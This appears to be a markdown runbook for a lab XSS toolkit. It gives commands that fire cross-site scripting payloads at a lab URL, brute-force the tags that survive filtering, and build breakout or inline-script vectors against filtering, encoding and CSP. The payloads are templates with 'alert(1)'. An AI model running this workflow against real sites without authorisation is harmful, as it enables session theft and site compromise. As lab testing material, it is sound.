# XSS

Defences: **input filtering**, **output encoding/escaping**, **CSP**.
- `driver`: fires payloads in a browser (auto = all source×context×payload; manual = pinned knobs).
- `bruteforce`: maps tags/events that survive filtering.

## 1. Auto
```
python -m lib.xss.driver <lab-url> --path <path> --param <p> --base <key=val>
```
Fires → load the printed URL in the lab browser. Done.

## 2. Nothing fires → classify from the raw reflection

| Reflection                    | Blocker         | Fix |
|-------------------------------|-----------------|-----|
| tag stripped / 400            | input filtering | §3a |
| `&lt;` `&quot;`               | HTML encoding   | §3b |
| `\"` `\\` in a JS string      | JS escaping     | §3b |
| intact & raw, no alert        | CSP             | §3c |

## 3. Manual run — craft the vector with `--payload`
`{js}` is replaced by `--js` (default `alert(1)`). 
Stored/form sink: add `--form-view <path> --form-field name=val`
(`--submit <sel>` if the submit button isn't the default `button[type=submit]`,
and `--click <sel>` if firing needs a click).

**a. filtering** — build the payload from a tag+event that survives the filter:
```
python -m lib.xss.bruteforce <lab-url> --path <path> --param <p> --base <key=val>
python -m lib.xss.driver <lab-url> --path <path> --param <p> --base <key=val> --payload '<allowed-tag ...={js}>'
```
**b. encoding/escaping** — build a breakout that survives the encode/escape:
```
python -m lib.xss.driver <lab-url> --path <path> --param <p> --base <key=val> --payload '<breakout ...{js}...>'
```
**c. CSP** — read the `Content-Security-Policy` header, loosen it, fire inline script:
```
python -m lib.xss.driver <lab-url> --path <path> --param <p> --base <key=val> --payload '<script>{js}</script>'
```
